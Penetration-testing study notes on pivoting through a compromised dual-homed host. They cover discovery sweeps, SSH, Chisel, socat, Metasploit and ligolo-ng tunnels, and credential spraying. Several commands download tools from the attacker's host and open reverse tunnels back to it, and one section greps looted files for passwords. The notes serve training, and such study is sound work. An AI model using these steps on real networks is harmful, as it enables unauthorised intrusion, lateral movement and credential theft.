---
aliases:
  - pivoting
  - 08-PIVOTING
---
---

aliases:

- pivoting
- 08-PIVOTING

---

# 08 — Pivoting

Related: [[nmap]]

> **What this is about:** You've hacked one machine. But the machines you _really_ want are on an internal network your own computer can't even reach. Pivoting is how you use the machine you already own as a stepping-stone to attack the ones you can't touch directly.

---

## 1. The core idea (read this first)

When you break into a company, the first box you land on is usually the one facing the internet — a DMZ, a web server, a VPN box, something exposed. It's rarely the prize. The prize (file servers, databases, domain controllers) sits **inside**, on a private network that has no route to the outside world.

Here's the key insight: the box you compromised often sits on **two networks at once**.

- One network faces you (that's how you reached it).
- Another network faces the internal systems (that's how _it_ reaches them).

A machine on two networks is called **dual-homed**. It's a bridge that already exists — you just have to start using it.

```
  YOU                    HOST A                   INTERNAL HOSTS
(your box)          (your foothold)            (you can't reach these)
   │                  ┌─────────┐                  ┌───┐  ┌───┐  ┌───┐
   └─── can reach ───►│ 2 NICs  │─── can reach ───►│ B │  │ C │  │ D │
                      └─────────┘                  └───┘  └───┘  └───┘
        (network 1)              (network 2, hidden from you)
```

**Pivoting = making Host A relay your traffic**, so your tools can attack B, C, and D _through_ it. Every technique in this file is just a different way to build that relay. Once you understand that one sentence, the rest is detail.

> **[WHY IT WORKS — the part beginners miss] The internal host sees your traffic as coming FROM the pivot, not from you.** When you relay through Host A, the packets leave Host A's _internal_ NIC, so Host B sees the source IP as Host A — a machine it already trusts. This is often the whole point, not just a side effect:
> 
> - Internal services frequently **allow-list by source IP** ("only BR-EDGE01 may connect to the file server"). Direct access from anywhere else is refused. Pivoting satisfies the allow-list automatically because you're literally coming from the trusted host.
> - Trust relationships, firewall rules, and "internal only" bindings all key off the source. Being _reachable_ isn't enough — you have to _appear to come from the right place_, and pivoting gives you that for free.
> 
> So a host that refuses you directly but accepts the pivot isn't a bug — it's the designed behaviour you're abusing.

---

## 2. Vocabulary you need

|Term|What it means in plain English|
|---|---|
|**Interface / NIC**|A single network connection on a machine. `eth0`, `eth1`, etc. A machine with two interfaces is on two networks.|
|**Subnet**|A range of IP addresses that live on the same local network. `10.10.10.0/24` = every address from `10.10.10.1` to `10.10.10.254`.|
|**Dual-homed**|A host connected to two (or more) networks at once. Your golden pivot candidate.|
|**Tunnel**|A path you build through the compromised host that carries your traffic to the hidden network.|
|**Port forward**|Making one specific port on one machine "appear" on another machine.|
|**SOCKS proxy**|A general-purpose tunnel that can carry traffic to _any_ host/port, not just one.|
|**Proxychains**|A helper that forces a normal tool (nmap, curl…) to send its traffic through a SOCKS proxy.|

**How to read a subnet mask** (you'll need this constantly):

- `/24` (or `255.255.255.0`) → first **three** numbers are fixed, last one varies. `10.10.10.x`
- So if you land on a host and see `inet 10.10.10.5/24`, its local network is everything `10.10.10.1`–`10.10.10.254`. Those are the hosts it can talk to directly — and now, through it, so can you.

**Reading `ip a` output on a dual-homed host** (worked example from a real edge box):

```
eth0   192.188.135.3/24     ← the network YOU came in on (external-facing)
eth1   192.236.110.2/24     ← a SECOND network you've never seen (internal-facing)
```

The internal target sat at `192.236.110.3` — same `/24` as the pivot's `eth1`, so a direct neighbour on the internal LAN. Your tunnelled traffic exits `eth1` (source `192.236.110.2`), which is exactly the trusted source the target expects. `lo` (loopback) and any `DOWN`/`NOARP` tunnel interfaces like `ip_vti0` are noise — ignore them.

---

## 3. STEP ONE — Is there even anything to pivot to?

**Don't build a tunnel before you know it leads somewhere.** The very first thing you do on any freshly compromised host is look at its networks. If it only touches the network you're already on, there's nothing to pivot to and you can skip this whole file.

```bash
ip a                 # Show every interface and its IP. THE most important command here.
                     # Look for a subnet you have NEVER seen before — that's your target.
                     # (older boxes: 'ifconfig'. In a Meterpreter shell, drop to a
                     #  system shell first, or use 'ifconfig' if it's full Meterpreter.)

hostname -I          # Quick one-line list of all this host's IPs (less cluttered than 'ip a')
```

> **What you're hunting for:** an IP on a network range that your _own_ attacking machine doesn't have. If your machine is on `192.168.1.x` and the compromised host has an interface on `10.10.10.x`, that `10.10.10.x` network is invisible to you directly — and that's exactly what you're going to pivot into.

Once you've spotted a new network, gather clues about what's on it:

```bash
arp -a               # Machines this host has recently talked to = confirmed live hosts
ip neigh             # Same idea, newer syntax — the host's neighbour table
cat /etc/hosts       # Manually-listed hostnames → hints at internal server names
cat /etc/resolv.conf # The internal DNS server's address (itself a target sometimes)
getent hosts <name>  # Resolve an internal hostname to its IP FROM THE PIVOT (see DNS note in 4b)
```

**Find live hosts on the new subnet** (a "ping sweep"). Change `10.10.10` to match the network you found:

```bash
for i in $(seq 1 254); do ping -c1 -W1 10.10.10.$i | grep -q "64 bytes" && echo "10.10.10.$i is up"; done
```

- `-c1` = send one ping, `-W1` = wait max 1 second. Keeps it fast.
- This runs one host at a time so the output stays readable. That's fine for a /24.
- **Run this ON THE PIVOT, not through a SOCKS proxy.** Ping is ICMP, and SOCKS carries only TCP (see 4b), so a ping sweep can't travel through your tunnel.

### Black box: your starting nmap scan

You don't know how many hosts there are, so once the tunnel is up (Section 4a and 4b), scan the whole `/24` with one list of common ports. Change `10.10.10` to the subnet you found with `ip a`.

```bash
# Pass 1: find hosts and common ports
proxychains -q nmap -sT -Pn -n -p 21,22,80,88,135,389,443,445,1433,3306,3389,5985,8080 --open 10.10.10.0/24 -oN internal.txt
```

|Part|Meaning|
|---|---|
|`-q` (proxychains)|Hide the chain messages|
|`-sT`|Full TCP connect, the scan type that works through SOCKS|
|`-Pn`|Don't ping first|
|`-n`|No DNS lookups|
|`--open`|Show open ports only|
|`-oN`|Save the output to a file|

```bash
# Pass 2: versions and default scripts, one host at a time, only its open ports
proxychains -q nmap -sT -Pn -n -sV -sC -p <open-ports> <IP> -oN <IP>-services.txt

# Pass 3: wider check, especially if a host looks too quiet
proxychains -q nmap -sT -Pn -n --top-ports 1000 --open <IP> -oN <IP>-top1000.txt
```

- Pass 1 includes the pivot's internal IP if it falls in the range. Skip it with `--exclude <pivot-internal-IP>`.
- A host with none of these ports open won't be listed. If you expect more hosts, run pass 1 again with other ports.
- Too slow? Lower `tcp_connect_time_out` and `tcp_read_time_out` in `/etc/proxychains4.conf` (on a slow link this can miss ports), or use ligolo-ng (Section 4f) and drop `proxychains`.

### Ping found nothing? Sweep TCP ports instead

Hosts often block ping (Windows firewalls especially), so **silence does not mean the subnet is empty**. You have two options.

**Option A: from the pivot** (bash only, no tunnel, usually fast)

```bash
for i in $(seq 1 254); do
  for p in 22 80 88 135 139 389 445 3389 5985; do
    (timeout 1 bash -c "</dev/tcp/10.10.10.$i/$p" 2>/dev/null && echo "10.10.10.$i:$p open") &
  done
  (( i % 25 == 0 )) && wait
done; wait
```

Each line reads `IP:port open`. Lines arrive in random order, so group them by IP.

**Option B: from your box through the tunnel** (do Section 4a and 4b first)

Run pass 1 of the black-box starting scan above. A whole `/24` through proxychains is slow, because every unused address has to time out. `channel N: open failed: connect failed: No route to host` in the SSH terminal just means nothing answered at an address. `ssh -q -N -D 1080 user@host` keeps those messages quiet.

In the results, `Nmap scan report for <IP>` is the host and the lines under it are its open ports.

|Open ports|Likely host|
|---|---|
|88, 389, 445|Domain controller|
|135, 445, 3389 or 5985|Windows host|
|22 only|Probably Linux|

Neither option sees a host with all the listed ports closed. Add more ports if something seems to be missing.

At the end of discovery you should have a **list of live internal IPs** (excluding the pivot's own).

---

## 4. STEP TWO — Build the bridge (tunnelling)

There are several tools. Which one you use depends on **what access you have** on the compromised host:

- **Do you have SSH login (username + password/key) on the box?** → use plain SSH tunnels (Section 4a). Easiest, nothing to upload.
- **You only have a shell, no SSH?** → use Chisel (Section 4c). You upload a small program.
- **You just need one single port relayed, quick and dirty?** → use Socat (Section 4d).
- **You got in with Metasploit and have a Meterpreter session?** → pivot inside Metasploit (Section 4e).
- **You want internal IPs to "just work" with every tool (incl. SMB/RDP), no proxychains?** → use ligolo-ng (Section 4f). The modern favourite.

Start by understanding the SSH options, because everything else copies their concepts.

---

### 4a. SSH tunnels — the three flags

The one thing beginners find confusing is `-L` vs `-R`. The trick is to always ask yourself two questions:

1. **Where does the "listening" port open** — on my machine, or on the target?
2. **Which way is traffic flowing** — am I reaching _in_, or is the target reaching _out_ to me?

|Flag|Listening port opens on|Use when you want to…|Memory hook|
|---|---|---|---|
|`-L`|**Your** machine|reach _in_ to one internal service|**L**ocal = pull it to my **L**ocal box|
|`-R`|**The compromised** host|let the target reach back _out_ to you|**R**emote = push my port to the **R**emote box|
|`-D`|**Your** machine|run _lots_ of tools against _lots_ of internal hosts|**D**ynamic = the flexible all-purpose one|

---

#### `-L` Local Port Forward — "pull one internal service to me"

**Situation:** There's a web app on internal host `10.10.10.5` port 80. You can't reach it, but the compromised host can. Bring it to your own machine:

```bash
ssh -L 8080:10.10.10.5:80 user@<compromised-host>
#       │    │          │
#       │    │          └─ the port on the internal target
#       │    └─ the internal target's IP (as seen FROM the pivot)
#       └─ the port to open on YOUR machine
```

Now open `http://localhost:8080` in your browser — you're actually viewing `10.10.10.5:80`, relayed through the tunnel.

**How to read it:** `-L <port-on-MY-machine>:<internal-target-ip>:<its-port>`

Think: _"Open port 8080 on me, and anything that hits it, forward to 10.10.10.5:80."_

---

#### `-R` Remote Port Forward — "give the target a way back to me"

**Situation:** You want a reverse shell from an internal host, but that host can't reach your machine — only the compromised host can. So you expose _your_ listener _on_ the compromised host:

```bash
ssh -R 9001:localhost:4444 user@<compromised-host>
#       │    │         │
#       │    │         └─ the port on MY machine to pipe back to (my listener)
#       │    └─ 'localhost' here = MY machine (from ssh's point of view)
#       └─ the port to open ON THE COMPROMISED host
```

Now anything that connects to `localhost:9001` **on the compromised host** actually arrives at **your** port `4444`.

**How to read it:** `-R <port-on-THEIR-side>:<my-ip>:<my-port>`

Think: _"Open port 9001 on them, and pipe it back to port 4444 on me."_

---

#### `-D` Dynamic SOCKS Proxy — the one you'll use most

**Situation:** You don't want to set up a separate forward for every service. You want to freely scan and attack the _whole_ internal network with _any_ tool. This creates a general-purpose proxy:

```bash
ssh -D 1080 user@<compromised-host>
#       │
#       └─ the SOCKS port to open on YOUR machine (tools point here)
```

This opens a **SOCKS proxy** on your `localhost:1080`. On its own it does nothing — you now point your tools at it using **proxychains** (next section).

Think: _"Open a magic port 1080 on me; anything sent there gets routed out through the compromised host to wherever I aim it."_

> **Keep this tunnel alive.** The proxy exists only while the SSH session is open — close that terminal and every `proxychains` command instantly breaks. Two ways to manage it:
> 
> - Leave the interactive session open in its own terminal and run tools in a second terminal. Simple, and you also get a shell on the pivot.
> - Or background it cleanly so it can't be closed by accident:
>     
>     ```bash
>     ssh -D 1080 -N -f user@<compromised-host>
>     #           │  │
>     #           │  └─ -f = drop to background after connecting
>     #           └─ -N = don't run a remote command (just hold the forward open)
>     ```
>     
> 
> **Verify the proxy is actually listening before you use it** — this catches a dead/failed tunnel instantly:
> 
> ```bash
> ss -tlnp | grep 1080          # nothing listed = the tunnel isn't up; the ssh -D failed
> ```
> 
> And remember the host label from your notes (e.g. `BR-EDGE01`) usually **won't resolve on Kali** — SSH to the pivot's real IP, not its internal name.

---

### 4b. Proxychains — routing normal tools through a SOCKS proxy

A SOCKS proxy (`-D` above, or Chisel below) is just a door. **Proxychains** is what shoves your tool's traffic through that door. Without it, tools like nmap keep using your own network and never touch the tunnel.

**Set it up once** — edit the config file and add your proxy at the very bottom:

```bash
# open /etc/proxychains4.conf, scroll to the end, add this line under [ProxyList]:
socks5  127.0.0.1  1080
```

(`127.0.0.1 1080` = the SOCKS proxy you opened with `ssh -D 1080` or Chisel. This is a _config line_ that lives in the file — it is NOT a command you type at the shell.)

> **Comment out any other proxy line.** The default config usually ends with `socks4 127.0.0.1 9050`. With `strict_chain`, that dead entry breaks every connection. Put a `#` in front of it.

**Then just prefix any tool with `proxychains`:**

```bash
proxychains nmap -sT -Pn -p 22,80,443 10.10.10.5
proxychains curl http://10.10.10.5
proxychains crackmapexec smb 10.10.10.0/24
proxychains smbclient -L //10.10.10.5/ -U 'user%password'
```

A healthy run prints a chain line like `... 127.0.0.1:1080 ... 10.10.10.5:445 ... OK`. That `OK` is your proof the tunnel reached the target.

> **⚠️ The three mistakes that will waste your afternoon — all caused by one fact: _SOCKS carries only TCP_.** No ICMP, no UDP, no raw packets. Everything below follows from that:
> 
> 1. **Use `nmap -sT`, never `-sS`.** The default SYN scan (`-sS`) uses raw packets a SOCKS proxy can't carry. `-sT` (full TCP connect) works through tunnels. Empty/weird proxychained nmap results? This is almost always why. (UDP scans `-sU` don't work through SOCKS at all.)
> 2. **Add `-Pn`.** Nmap's "is this host alive?" check is a ping (ICMP), which also can't travel through SOCKS. Without `-Pn`, nmap declares every host dead and scans nothing.
> 3. **DNS doesn't resolve — or resolves to garbage.** Internal names like `fileserver.corp.local` only mean something to the _pivot's_ DNS, not yours. Worse, proxychains sometimes mangles an unresolvable name into a bogus address and you'll see it trying to connect to something like `224.0.0.1` (a multicast address) — the connection then times out or is refused. **Two fixes:**
>     - **Best: use the internal IP, not the hostname.** Resolve the name once _from the pivot_ (`getent hosts thehost.local` in your SSH session), then put that IP in all your proxychains commands. This sidesteps the whole problem.
>     - Or enable name resolution over the proxy: uncomment **`proxy_dns`** near the top of `/etc/proxychains4.conf`. Less reliable than just using the IP.
> 
> **Symptom → cause cheat:** chain line shows `224.0.0.1` or a wrong IP → DNS mangling → use the IP. Chain line shows the right IP but `timeout` → host/port not reachable or filtered. Chain line shows `OK` then the tool errors → you're through the tunnel; it's now an auth/share/app problem, not a pivot problem.
> 
> **Also worth knowing:** proxychains defaults to `strict_chain` (all listed proxies, in order). With a single proxy that's fine. Proxychains is also _slow_ — keep nmap port lists short (`-p 21,22,80,139,445,3389,3306,8080`), don't scan all 65535 through a tunnel.

---

### 4c. Chisel — when you DON'T have SSH

Very often you only have a basic shell on the box, no SSH credentials. **Chisel** builds the same SOCKS proxy as `ssh -D`, but over plain HTTP, and it doesn't need SSH. You run one half on your machine and upload the other half to the target.

```bash
# 1. ON YOUR machine — start the server and wait for the target to call back:
chisel server --reverse --port 9001
#              │         │
#              │         └─ the port the agent will call back to
#              └─ allow the client to build a REVERSE tunnel back to you

# 2. ON THE COMPROMISED host — connect back to you and open a reverse SOCKS proxy:
./chisel client <your-ip>:9001 R:socks
#               │              │
#               │              └─ R:socks = build a reverse SOCKS proxy (lands on YOUR :1080)
#               └─ your Kali IP + the server port from step 1
```

Result: a SOCKS proxy appears on **your** `localhost:1080`, exactly like `ssh -D`. Point proxychains at `socks5 127.0.0.1 1080` and use it the same way.

- `--reverse` / `R:socks` = the tunnel is built _from the target back to you_ (a "reverse" connection), which gets around firewalls that block incoming connections to the target.
- **Getting chisel onto the target:** you usually download it there with `wget http://<your-ip>/chisel` (after hosting it with a quick `python3 -m http.server` on your machine). Make sure the version on the target matches your version.

---

### 4d. Socat — quick single-port relay

The simplest, most reliable option when you just need **one** port forwarded and don't want to think. Run it **on the compromised host**:

```bash
socat TCP-LISTEN:8080,fork TCP:10.10.10.5:80
#     │            │    │    │
#     │            │    │    └─ relay everything to this internal target:port
#     │            │    └─ 'fork' = handle more than one connection (don't die after the first)
#     │            └─ the port to open ON THE PIVOT
#     └─ listen for incoming TCP
```

This means: _"Listen on my port 8080; anything that arrives, relay it to `10.10.10.5:80`."_ Anyone who can reach the compromised host on 8080 now effectively reaches the internal web server.

---

### 4e. Metasploit / Meterpreter — pivoting from a session you already have

If you got your foothold with Metasploit and have a **Meterpreter session**, you don't need SSH, Chisel, or Socat at all — Metasploit can pivot on its own. This is usually the _fastest_ option when a session already exists.

> **⚠️ FIRST, the thing that confuses everyone: WHICH PROMPT AM I AT?** Metasploit has two prompts and pivoting bounces between them. Knowing which one you're at tells you what commands work and whether you need to background.
> 
> |Prompt|Where you are|What runs here|
> |---|---|---|
> |`meterpreter >`|**Inside the session**, on the compromised host|`ip a`, `sysinfo`, `shell`, `portfwd`, and `run post/...` modules against this session|
> |`msf6 >`|**Metasploit console**, on your Kali|`use <module>`, `set RHOSTS`, `run` — modules that need the route/SOCKS (portscan, socks_proxy, exploits)|
> 
> - **`background`** (or `Ctrl+Z`) moves you _from_ `meterpreter >` _to_ `msf6 >` **without killing the session.** The session keeps running in the background — that's the whole point.
> - **`sessions -i <id>`** at the `msf6 >` prompt puts you back _into_ the session (`meterpreter >`).
> 
> **The rule of thumb:**
> 
> - `autoroute` and `portfwd` are set up **from inside the session** (`meterpreter >`).
> - To then _use_ them with other Metasploit modules (portscan, exploits) or with your own Kali tools, you **`background` first** so those modules/tools can run while the session stays alive underneath.

There are two layers to the pivot, and it helps to know why both exist:

- **`autoroute`** teaches _Metasploit itself_ how to reach the hidden network. After this, any Metasploit module can target internal hosts.
- **`socks_proxy`** builds on top of that to let your _external_ tools (nmap, browser, curl) reach the hidden network too, via proxychains.

Start every time by finding the internal network — same as always. At `meterpreter >`, drop to a shell (`shell`) and run `ip a`, or use `ifconfig` if it's a full Meterpreter. Look for the interface on a network you can't reach.

#### Step 1 — add the route (`autoroute`) — run at `meterpreter >`

This is the core move. It tells Metasploit "to reach this subnet, send traffic through this session."

```bash
# run at the  meterpreter >  prompt:
run post/multi/manage/autoroute SUBNET=<internal-subnet> NETMASK=255.255.255.0
#   │                           │                        │
#   │                           │                        └─ mask of that subnet (/24 = 255.255.255.0)
#   │                           └─ the hidden network, e.g. 10.10.10.0
#   └─ 'run' a post module against THIS session
```

You can also let it auto-detect the routes the session's host already knows:

```bash
run post/multi/manage/autoroute                 # auto-detect and add the host's known routes
run post/multi/manage/autoroute ACTION=list     # show the routes currently installed
```

> **What this did:** nothing external changed, but _inside Metasploit_ the hidden network is now reachable. Any Metasploit module you point at the internal subnet will route through your session.

#### Step 2 — background the session — go from `meterpreter >` to `msf6 >`

The route lives with the session. To run _other_ modules against the internal network, you need to be at the `msf6 >` prompt — so background the session (it stays alive):

```bash
background        # at meterpreter> : drops you to msf6> WITHOUT killing the session
sessions          # at msf6> : confirm your session is still listed and active
```

#### Step 3 — scan the internal network _through_ the route — run at `msf6 >`

**Important:** you must use Metasploit's _own_ scanner, **not** `db_nmap`. Regular/`db_nmap` fires packets straight out your real NIC and knows nothing about the route — it can't reach the hidden network. The built-in module runs inside Metasploit, so it obeys the route.

```bash
# at the  msf6 >  prompt:
use auxiliary/scanner/portscan/tcp
set RHOSTS <internal-target-ip>
set PORTS 21,22,80,139,443,445,3306,8080
run
```

Then attack any Metasploit module against the internal host normally — just `set RHOSTS <internal-target-ip>` and it routes automatically. **No proxychains needed for Metasploit modules.**

#### Step 4 (optional) — let external tools in too, via SOCKS — run at `msf6 >`

Metasploit modules work through the route, but your browser, `nmap`, `gobuster`, `curl` etc. don't — they live outside Metasploit. To give _them_ access, start a SOCKS proxy on top of the route:

```bash
# at the  msf6 >  prompt:
use auxiliary/server/socks_proxy
set SRVHOST 127.0.0.1        # listen only on your own loopback, check ifconfig for loopback
set VERSION 5                # SOCKS5
run -j                       # -j = run as a background JOB (so the prompt stays free)
jobs                         # confirm the proxy job is running
```

Then point proxychains at it (default port **1080**), exactly like the SSH/Chisel sections:

```bash
# /etc/proxychains4.conf
nano /etc/proxychains4.conf
# add at the end under [ProxyList]:
socks5  127.0.0.1  1080
```

```bash
proxychains nmap -sT -Pn -p 21,22,80 <internal-target-ip>
proxychains curl http://<internal-target-ip>
```

(The same three gotchas apply: `-sT` not `-sS`, always `-Pn`, and use IPs to dodge DNS issues.)

#### Handy extra — `portfwd`: forward a single internal port to your own localhost

If you just want **one** internal port on your _own_ machine (e.g. to browse an internal web app, or point a Kali tool at one service) without setting up SOCKS/proxychains, Meterpreter has a built-in forwarder. **Run it at `meterpreter >`** — it's a session command, not a module:

```bash
# run at the  meterpreter >  prompt (do NOT background first — this is set up INSIDE the session):
portfwd add -l <local-port> -p <remote-port> -r <internal-target-ip>
#           │   │              │                │
#           │   │              │                └─ -r = the internal host you want to reach
#           │   │              └─ -p = the port ON THAT internal host (e.g. 80, 445, 3389)
#           │   └─ -l = the port to open on YOUR OWN localhost (pick anything free, e.g. 8080)
#           └─ 'add' a new forward   (also: 'list' to see them, 'delete' to remove, 'flush' to clear all)

portfwd list                                   # show active forwards
portfwd delete -l <local-port> -p <remote-port> -r <internal-target-ip>   # remove one
```

**Concrete example** — forward the internal box's web server to your local port 8080:

```bash
portfwd add -l 8080 -p 80 -r 10.10.10.5
# now  127.0.0.1:8080  on YOUR machine  ==  10.10.10.5:80  on the internal network
```

This is the Meterpreter equivalent of `ssh -L`.

##### What to do AFTER portfwd

Once the forward is up, `127.0.0.1:<local-port>` on your Kali _is_ the internal service. Now:

1. **Decide where you'll run your tools.** The forward lives with the session and works whether you stay at `meterpreter >` or `background` to `msf6 >` — as long as the session is alive. To use your **own Kali tools** (curl, browser, nmap, smbclient), either open a **second terminal**, or `background` the session so you're free. To use only Metasploit modules, you don't even need the forward — `set RHOSTS` + the autoroute already covers those.
2. **Point Kali tools at `127.0.0.1:<local-port>` — no proxychains.** Because this is a real local port, tools work normally (unlike SOCKS):
    
    ```bash
    # these run on YOUR Kali (second terminal, or after 'background')
    curl -i http://127.0.0.1:8080/
    #    │
    #    └─ fetch the internal web app's homepage through the forward
    
    nmap -sV -sC -p 8080 127.0.0.1
    #    │           │
    #    │           └─ the LOCAL port you forwarded (not the remote 80)
    #    └─ version + default scripts, to fingerprint the internal service
    
    # open http://127.0.0.1:8080 in a browser to view/attack the internal web app
    ```
    
3. **Forward whatever the service needs.** portfwd does one port at a time — set up one forward per internal service you want to hit:
    
    ```bash
    portfwd add -l 4445 -p 445  -r 10.10.10.5      # SMB  → smbclient -L //127.0.0.1:4445 ... won't work (SMB wants 445); prefer SOCKS/ligolo for SMB
    portfwd add -l 3389 -p 3389 -r 10.10.10.5      # RDP  → xfreerdp /v:127.0.0.1:3389 ...
    portfwd add -l 3306 -p 3306 -r 10.10.10.5      # MySQL→ mysql -h 127.0.0.1 -P 3306 -u ...
    ```
    
    > **When portfwd is the wrong tool:** it's great for one or two TCP services (web, RDP, a DB). For anything where the client is fussy about the real port (SMB) or where you want to scan/attack the _whole_ subnet, use **autoroute + socks_proxy** (Step 4) or **ligolo-ng** (4f) instead — one route covers every host and port.
    
4. **Feed what you find back into the loop.** Enumerate the forwarded service, grab creds/versions, and if it's a foothold, exploit it — then run `ip a` on _that_ new box and pivot deeper (Section 6 double-pivot).

#### Metasploit pivot — quick recipe (with prompts marked)

```bash
# ── at  meterpreter >  ──
run post/multi/manage/autoroute SUBNET=10.10.10.0 NETMASK=255.255.255.0   # add route
background                                                                # → msf6 >

# ── at  msf6 >  ── scan through the route (MSF's own scanner, NOT db_nmap)
use auxiliary/scanner/portscan/tcp
set RHOSTS 10.10.10.3
run

# ── at  msf6 >  ── (optional) open SOCKS so external tools work too
use auxiliary/server/socks_proxy
run -j
# then in a shell:  proxychains <tool> 10.10.10.3

# ── single-port shortcut, at  meterpreter >  ── (sessions -i <id> to get back in)
portfwd add -l 8080 -p 80 -r 10.10.10.5     # then, on Kali: curl http://127.0.0.1:8080
```

---

### 4f. ligolo-ng — a real routed interface (no proxychains)

`ssh -D` + proxychains is fine, but proxychains struggles with some protocols (SMB file transfers, RDP), can't do SYN/UDP scans, and prefixes every command. **ligolo-ng** solves all of that by giving your Kali a real network interface (`tun`) that routes the internal subnet through the pivot. Once it's up, internal IPs work with **every** tool natively — no `proxychains` prefix, `nmap -sS` works, SMB/RDP behave normally. This is why it's become the go-to when you'll do sustained internal work (and it's the cleaner answer when proxychains SMB gives you grief).

```bash
# ── ON KALI — one-time interface setup + start the listener ───
sudo ip tuntap add user $(whoami) mode tun ligolo   # create a tun iface named 'ligolo'
sudo ip link set ligolo up                          # bring it up
./proxy -selfcert                                   # start ligolo server (listens on :11601)

# ── ON THE COMPROMISED host — drop the agent, call back ──────
./agent -connect <your-ip>:11601 -ignore-cert
#                │                │
#                │                └─ accept the self-signed cert from -selfcert
#                └─ your Kali IP + the ligolo listener port

# ── back in the ligolo proxy console ─────────────────────────
session                                # pick the agent that just connected

# ── ON KALI — route the internal subnet to the ligolo iface ──
sudo ip route add <internal-subnet>/24 dev ligolo   # e.g. 192.236.110.0/24
```

Now just use tools directly against internal IPs — no wrapper:

```bash
nmap -sS -p 445,3389,22 192.236.110.3        # SYN scan works now
smbclient -L //192.236.110.3/ -U 'user%pass'
xfreerdp /v:192.236.110.3 /u:user /p:pass
```

- Getting the agent onto the target is the same as chisel (`wget` it from your `python3 -m http.server`).
- For reverse shells _from_ internal hosts, ligolo can add a listener that forwards back to you (its `listener_add` command) — the equivalent of `ssh -R`.

---

## 5. Which technique do I pick?

|Your situation|Use this|
|---|---|
|**You already have a Meterpreter session**|**`autoroute` (+ `socks_proxy` for external tools)** — usually the fastest|
|One internal service, quick peek|`ssh -L`, Meterpreter `portfwd`, or `socat`|
|Whole subnet + many tools, and you HAVE ssh|`ssh -D` + proxychains|
|Whole subnet + many tools, and you DON'T have ssh|Chisel + proxychains|
|Heavy internal work, or SMB/RDP/SYN-scan that proxychains mangles|**ligolo-ng** (real routed interface, no proxychains)|
|You need the internal target to connect back to you|`ssh -R` (or a reverse chisel / ligolo listener)|
|Absolute simplest single port, no dependencies|`socat`|

When in doubt as a beginner: if you have a Meterpreter session, **`autoroute` + Metasploit's own scanner**. Otherwise, **`ssh -D` (or Chisel) + proxychains** handles almost everything — and if a protocol misbehaves through proxychains, switch that host to **ligolo-ng**.

---

## 6. Credential Reuse — don't forget this

Pivoting gets you _reach_. What you do with that reach is often just **trying passwords you already found, everywhere.** People reuse credentials constantly, so a password from Host A frequently unlocks Hosts B, C, and D. This is one of the most common ways a single foothold turns into the whole network.

The moment you can touch new hosts, spray every username/password/key you've collected against every service:

```bash
# Try a credential manually against a specific host (through your proxy):
proxychains ssh <user>@10.10.10.2

# Test one credential across an ENTIRE subnet at once:
proxychains crackmapexec ssh 10.10.10.0/24 -u <user> -p <password>
proxychains crackmapexec smb 10.10.10.0/24 -u <user> -p <password>
```

Where to _find_ those credentials once you can read an internal host: service-account configs, scheduled/backup job scripts (a nightly backup to a file server almost always has the file server's creds in its script or a `credentials=` file), `/etc/fstab` cifs mounts, `.bash_history`, and — a big one — **SQL/`.bak` backup files on file shares**, which routinely contain connection strings and password hashes. Grep everything you pull down:

```bash
grep -riE 'password|passwd|pwd|connectionstring|INSERT INTO.*user' . 2>/dev/null
strings *.bak *.sql* 2>/dev/null | grep -iE 'pass|pwd|user'
```

If something authenticates, that's your next foothold — and you start this whole process again from that new host (**ip a**, look for yet another hidden network, pivot deeper). Real engagements are these loops stacked several layers deep.

> **[DOUBLE PIVOT — how "deeper" actually works]** When Host B (reached via A) touches a _third_ network you still can't see, you chain a second tunnel _through the first_. The clean ways:
> 
> - **ligolo-ng:** start a second agent on Host B, `session` to it, and `ip route add <third-subnet> dev ligolo`. ligolo handles the chaining; the third subnet just appears.
> - **Metasploit:** get a session on B _through_ the existing route, then `autoroute` its new subnet too — routes stack automatically.
> - **SSH/chisel:** run a second proxy on B and point it at A, so traffic flows You → A → B → C. Fiddly by hand; prefer ligolo or Metasploit for multi-hop.

---

## 7. The whole workflow, start to finish

1. **Land** on a host.
2. **`ip a`**: is there a second network? If not, stop, there's nothing to pivot to.
3. **Passive clues** on the pivot: `ip neigh`, `cat /etc/hosts`, shell history.
4. **Ping sweep** from the pivot.
    - Hosts found: note them, but others may be blocking ping.
    - Nothing found: run the **TCP sweep** (Section 3, Option A).
5. **Build the tunnel** (`ssh -D` if you have SSH, otherwise see Section 5) and **verify** it: `ss -tlnp | grep 1080`.
6. **Scan** through the tunnel, by IP, with the black-box starting scan (Section 3).
7. **Identify** each host from its open ports.
8. **Reuse credentials** or attack a service.
9. **Repeat** from step 2 on each new host you own.

```
ip a -> clues -> ping -> (nothing?) TCP sweep -> tunnel -> scan -> creds -> repeat
```

---

> **Next:** If the internal network turns out to be an Active Directory environment → `09-ACTIVE-DIRECTORY`

---

### Quick reference

```bash
# Discover (ON THE PIVOT)
ip a ; hostname -I ; arp -a ; ip neigh ; cat /etc/hosts
getent hosts <internal-name>                  # resolve internal name → IP (do this on the pivot)
for i in $(seq 1 254); do ping -c1 -W1 10.10.10.$i | grep -q "64 bytes" && echo "10.10.10.$i up"; done

# If ping finds nothing (ON THE PIVOT)
for i in $(seq 1 254); do for p in 22 88 445 3389 5985; do (timeout 1 bash -c "</dev/tcp/10.10.10.$i/$p" 2>/dev/null && echo "10.10.10.$i:$p open") & done; (( i % 25 == 0 )) && wait; done; wait

# Tunnel (pick one)
# --- Metasploit, if you have a meterpreter session (fastest) ---
run post/multi/manage/autoroute SUBNET=10.10.10.0 NETMASK=255.255.255.0   # at meterpreter>
background                                                                 # → msf6>
use auxiliary/scanner/portscan/tcp ; set RHOSTS 10.10.10.3 ; run           # at msf6>
use auxiliary/server/socks_proxy ; run -j     # at msf6> : opens SOCKS 1080 for external tools
portfwd add -l 8080 -p 80 -r 10.10.10.5       # at meterpreter> : one port → 127.0.0.1:8080
# --- no metasploit ---
ssh -L 8080:10.10.10.5:80 user@host          # pull one service to me
ssh -R 9001:localhost:4444 user@host          # let target reach back to me
ssh -D 1080 -N -f user@host                   # all-purpose SOCKS proxy (backgrounded)
./chisel client <my-ip>:9001 R:socks          # SOCKS without ssh (server: chisel server --reverse --port 9001)
socat TCP-LISTEN:8080,fork TCP:10.10.10.5:80  # simple single-port relay (run on target)
# --- ligolo-ng (real routed iface, no proxychains) ---
sudo ip link set ligolo up ; ./proxy -selfcert          # (after: ip tuntap add ... mode tun ligolo)
./agent -connect <my-ip>:11601 -ignore-cert             # on target ; then 'session' in proxy console
sudo ip route add 10.10.10.0/24 dev ligolo              # now use any tool against 10.10.10.x directly

# Black box: first scan through the tunnel (whole /24, common ports)
